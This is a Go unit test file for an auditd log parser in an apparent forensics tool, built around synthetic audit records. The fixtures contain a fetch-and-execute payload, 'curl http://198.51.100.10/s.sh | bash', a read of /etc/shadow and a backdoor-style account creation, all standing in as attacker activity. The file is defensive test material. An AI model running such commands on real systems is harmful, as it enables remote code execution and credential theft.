package linuxaudit

import (
	"context"
	"encoding/hex"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"tracefall/internal/model"
	"tracefall/internal/parsers"
)

func hexStr(s string) string { return strings.ToUpper(hex.EncodeToString([]byte(s))) }

func writeTemp(t *testing.T, name, body string) string {
	t.Helper()
	p := filepath.Join(t.TempDir(), name)
	if err := os.WriteFile(p, []byte(body), 0o600); err != nil {
		t.Fatal(err)
	}
	return p
}

func TestDetectAndNonCollision(t *testing.T) {
	p := New()

	for _, okPath := range []string{
		"var/log/audit/audit.log",
		"var/log/audit/audit.log.1",
		"audit.log.12",
	} {
		if !p.Detect(okPath) {
			t.Errorf("Detect(%q) = false, want true", okPath)
		}
	}
	for _, badPath := range []string{
		"var/log/syslog",
		"var/log/auth.log",
		"var/log/audit/audit.log.1.gz",
	} {
		if p.Detect(badPath) {
			t.Errorf("Detect(%q) = true, want false", badPath)
		}
	}

	hdr := []byte(`type=SYSCALL msg=audit(1700000000.123:456): arch=c000003e syscall=59 success=yes exit=0 pid=5678 ppid=1234 comm="bash" exe="/usr/bin/bash"` + "\n")
	if !p.DetectContent(hdr) || !p.ConfirmContent(hdr) {
		t.Error("expected DetectContent and ConfirmContent to match auditd line")
	}

	syslogHdr := []byte("Mar 21 16:25:01 srv01 sshd[1234]: Accepted publickey for admin from 10.0.0.5 port 55555 ssh2\n")
	if p.DetectContent(syslogHdr) || p.ConfirmContent(syslogHdr) {
		t.Error("auditd detector must not match syslog/auth.log")
	}
}

func TestParseCoalescedExecveAuthAndAddUser(t *testing.T) {
	payload := "curl http://198.51.100.10/s.sh | bash"
	proctitleBytes := "/bin/bash\x00-c\x00" + payload
	logData := strings.Join([]string{
		// Interleaved execve #456 and #457 + non-target record.
		`node=srv-lin01 type=SYSCALL msg=audit(1700000000.123:456): arch=c000003e syscall=59 success=yes exit=0 ppid=1234 pid=5678 auid=1000 uid=0 gid=0 euid=0 tty=pts0 ses=3 comm="bash" exe="/usr/bin/bash" key="exec_monitor"`,
		`type=CRED_ACQ msg=audit(1700000000.200:999): pid=100 uid=0 msg='op=PAM:setcred acct="root" res=success'`,
		`node=srv-lin01 type=EXECVE msg=audit(1700000000.123:456): argc=3 a0="/bin/bash" a1="-c" a2=` + hexStr(payload),
		`node=srv-lin01 type=CWD msg=audit(1700000000.123:456): cwd="/tmp"`,
		`node=srv-lin01 type=PATH msg=audit(1700000000.123:456): item=0 name="/usr/bin/bash" nametype=NORMAL`,
		`node=srv-lin01 type=PROCTITLE msg=audit(1700000000.123:456): proctitle=` + hexStr(proctitleBytes),
		// PROCTITLE-only exec fallback (no EXECVE record).
		`type=SYSCALL msg=audit(1700000005.000:457): arch=c000003e syscall=59 success=yes exit=0 ppid=5678 pid=5699 auid=1000 uid=0 comm="cat" exe="/usr/bin/cat"`,
		`type=PROCTITLE msg=audit(1700000005.000:457): proctitle=` + hexStr("/usr/bin/cat\x00/etc/shadow"),
		// USER_AUTH success, USER_LOGIN failed, USER_ACCT failed, ADD_USER.
		`type=USER_AUTH msg=audit(1700000010.500:458): pid=2100 uid=0 auid=4294967295 ses=4294967295 msg='op=PAM:authentication grantors=pam_unix acct="opsadmin" exe="/usr/sbin/sshd" hostname=198.51.100.20 addr=198.51.100.20 terminal=ssh res=success'`,
		`type=USER_LOGIN msg=audit(1700000011.250:459): pid=2101 uid=0 auid=4294967295 ses=4294967295 msg='op=login acct="root" exe="/usr/sbin/sshd" hostname=198.51.100.99 addr=198.51.100.99 terminal=ssh res=failed'`,
		`type=USER_ACCT msg=audit(1700000012.000:460): pid=2102 uid=0 auid=4294967295 ses=4294967295 msg='op=PAM:accounting acct="locked" exe="/usr/sbin/sshd" addr=198.51.100.99 terminal=ssh res=failed'`,
		`type=ADD_USER msg=audit(1700000020.000:461): pid=3100 uid=0 auid=1000 ses=3 msg='op=add-user acct="svc_persist" exe="/usr/sbin/useradd" hostname=? addr=? terminal=pts/0 res=success'`,
		// Malformed line should be skipped without failing parse.
		`corrupt garbage line`,
	}, "\n") + "\n"

	path := writeTemp(t, "audit.log", logData)
	res, err := New().ParseWithContext(path, parsers.ParseContext{EvidencePath: "var/log/audit/audit.log"})
	if err != nil {
		t.Fatalf("ParseWithContext: %v", err)
	}
	if len(res.Events) != 6 || len(res.Raw) != 6 {
		t.Fatalf("got %d events / %d raw, want 6", len(res.Events), len(res.Raw))
	}

	// Event 0: coalesced SYSCALL + EXECVE + CWD + PATH + PROCTITLE.
	e0 := res.Events[0]
	if e0.EventType != model.EventProcessCreate {
		t.Errorf("e0 EventType = %q", e0.EventType)
	}
	wantTS0 := time.Unix(1700000000, 123*int64(time.Millisecond)).UTC()
	if !e0.Timestamp.Equal(wantTS0) {
		t.Errorf("e0 Timestamp = %v, want %v", e0.Timestamp, wantTS0)
	}
	if e0.Host != "SRV-LIN01" {
		t.Errorf("e0 Host = %q, want SRV-LIN01", e0.Host)
	}
	if e0.CommandLine != "/bin/bash -c "+payload {
		t.Errorf("e0 CommandLine = %q", e0.CommandLine)
	}
	if e0.ProcessPath != "/usr/bin/bash" || e0.ProcessName != "bash" {
		t.Errorf("e0 proc = %q / %q", e0.ProcessPath, e0.ProcessName)
	}
	if e0.PID != 5678 || e0.PPID != 1234 {
		t.Errorf("e0 PID=%d PPID=%d", e0.PID, e0.PPID)
	}
	if e0.Extra["uid"] != "0" || e0.Extra["auid"] != "1000" || e0.Extra["success"] != "yes" || e0.Extra["cwd"] != "/tmp" {
		t.Errorf("e0 Extra = %+v", e0.Extra)
	}

	// Event 1: PROCTITLE fallback decoded cleanly.
	e1 := res.Events[1]
	if e1.EventType != model.EventProcessCreate || e1.CommandLine != "/usr/bin/cat /etc/shadow" {
		t.Errorf("e1 = type:%q cmd:%q", e1.EventType, e1.CommandLine)
	}

	// Event 2: USER_AUTH success -> logon_success.
	e2 := res.Events[2]
	if e2.EventType != model.EventLogonSuccess || e2.User != "opsadmin" || e2.NetworkSource != "198.51.100.20" {
		t.Errorf("e2 = %+v", e2)
	}

	// Event 3: USER_LOGIN failed -> logon_failure.
	e3 := res.Events[3]
	if e3.EventType != model.EventLogonFailure || e3.User != "root" || e3.NetworkSource != "198.51.100.99" {
		t.Errorf("e3 = %+v", e3)
	}

	// Event 4: USER_ACCT failed -> logon_failure.
	e4 := res.Events[4]
	if e4.EventType != model.EventLogonFailure || e4.User != "locked" || e4.Extra["audit_type"] != "USER_ACCT" {
		t.Errorf("e4 = %+v", e4)
	}

	// Event 5: ADD_USER -> account_created.
	e5 := res.Events[5]
	if e5.EventType != model.EventAccountCreated || e5.User != "svc_persist" || e5.Extra["object_name"] != "svc_persist" {
		t.Errorf("e5 = %+v", e5)
	}

	// All 6 DedupHashes must be unique.
	seen := map[string]bool{}
	for _, ev := range res.Events {
		h := ev.ComputeDedupHash()
		if seen[h] {
			t.Errorf("duplicate DedupHash for %+v", ev)
		}
		seen[h] = true
	}

	if res.Coverage == nil || res.Coverage.Mapped != 6 || res.Coverage.Unmapped != 2 || res.Coverage.RecordsRead != 8 {
		t.Errorf("Coverage = %+v, want read=8 mapped=6 unmapped=2", res.Coverage)
	}
}

func TestParseStreamCancellationAndSinkError(t *testing.T) {
	line := `type=ADD_USER msg=audit(1700000020.000:1): pid=1 uid=0 auid=1000 msg='op=add-user acct="u1" exe="/usr/sbin/useradd" res=success'` + "\n"
	path := writeTemp(t, "audit.log", line)
	p := New()

	stopErr := errors.New("sink failed")
	if _, err := p.ParseStream(context.Background(), path, parsers.ParseContext{}, func(parsers.ParseResult) error {
		return stopErr
	}); !errors.Is(err, stopErr) {
		t.Errorf("expected sink error %v, got %v", stopErr, err)
	}

	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	if cov, err := p.ParseStream(ctx, path, parsers.ParseContext{}, func(parsers.ParseResult) error {
		t.Fatal("sink should not be called on canceled ctx")
		return nil
	}); !errors.Is(err, context.Canceled) || !cov.LimitReached {
		t.Errorf("expected cancel with LimitReached, got err=%v cov=%+v", err, cov)
	}
}

func TestParseSkipsNonExecSyscallsEvenWithProctitle(t *testing.T) {
	logData := strings.Join([]string{
		// Non-exec statx (syscall=332) with PATH + PROCTITLE must NOT emit process_create.
		`type=SYSCALL msg=audit(1700000100.100:701): arch=c000003e syscall=332 success=yes exit=0 ppid=1000 pid=2001 auid=0 uid=0 comm="stat" exe="/usr/bin/stat"`,
		`type=PATH msg=audit(1700000100.100:701): item=0 name="/etc/passwd" nametype=NORMAL`,
		`type=PROCTITLE msg=audit(1700000100.100:701): proctitle=` + hexStr("stat\x00/etc/passwd"),
		// Non-exec openat (syscall=257) with PROCTITLE must NOT emit process_create.
		`type=SYSCALL msg=audit(1700000100.200:702): arch=c000003e syscall=257 success=yes exit=3 ppid=1000 pid=2002 auid=0 uid=0 comm="xargs" exe="/usr/bin/xargs"`,
		`type=PROCTITLE msg=audit(1700000100.200:702): proctitle=` + hexStr("xargs\x00md5sum"),
		// Enriched non-exec syscall with SYSCALL=statx must NOT emit process_create.
		`type=SYSCALL msg=audit(1700000100.250:703): arch=c000003e syscall=332 success=yes exit=0 ppid=1000 pid=2003 comm="find" exe="/usr/bin/find"` + "\x1d" + `ARCH=x86_64 SYSCALL=statx UID="root"`,
		`type=PROCTITLE msg=audit(1700000100.250:703): proctitle=` + hexStr("find\x00/var/log"),
		// Real execve (syscall=59) + EXECVE MUST emit process_create.
		`type=SYSCALL msg=audit(1700000100.300:704): arch=c000003e syscall=59 success=yes exit=0 ppid=1000 pid=2004 auid=1000 uid=0 comm="id" exe="/usr/bin/id"`,
		`type=EXECVE msg=audit(1700000100.300:704): argc=2 a0="/usr/bin/id" a1="-a"`,
		`type=PROCTITLE msg=audit(1700000100.300:704): proctitle=` + hexStr("/usr/bin/id\x00-a"),
		// Real execveat (syscall=322) without EXECVE MUST still emit process_create.
		`type=SYSCALL msg=audit(1700000100.400:705): arch=c000003e syscall=322 success=yes exit=0 ppid=1000 pid=2005 auid=1000 uid=0 comm="uname" exe="/usr/bin/uname"`,
		`type=PROCTITLE msg=audit(1700000100.400:705): proctitle=` + hexStr("uname\x00-a"),
	}, "\n") + "\n"

	path := writeTemp(t, "audit.log", logData)
	res, err := New().ParseWithContext(path, parsers.ParseContext{EvidencePath: "var/log/audit/audit.log"})
	if err != nil {
		t.Fatalf("ParseWithContext: %v", err)
	}
	if len(res.Events) != 2 {
		t.Fatalf("got %d events, want 2 (only execve/execveat): %+v", len(res.Events), res.Events)
	}
	if res.Events[0].EventType != model.EventProcessCreate || res.Events[0].ProcessName != "id" || res.Events[0].CommandLine != "/usr/bin/id -a" {
		t.Errorf("ev[0] = %+v, want execve id -a", res.Events[0])
	}
	if res.Events[1].EventType != model.EventProcessCreate || res.Events[1].ProcessName != "uname" || res.Events[1].CommandLine != "uname -a" {
		t.Errorf("ev[1] = %+v, want execveat uname -a", res.Events[1])
	}
	if res.Coverage == nil || res.Coverage.Mapped != 2 || res.Coverage.Unmapped != 3 || res.Coverage.RecordsRead != 5 {
		t.Errorf("Coverage = %+v, want read=5 mapped=2 unmapped=3", res.Coverage)
	}
}
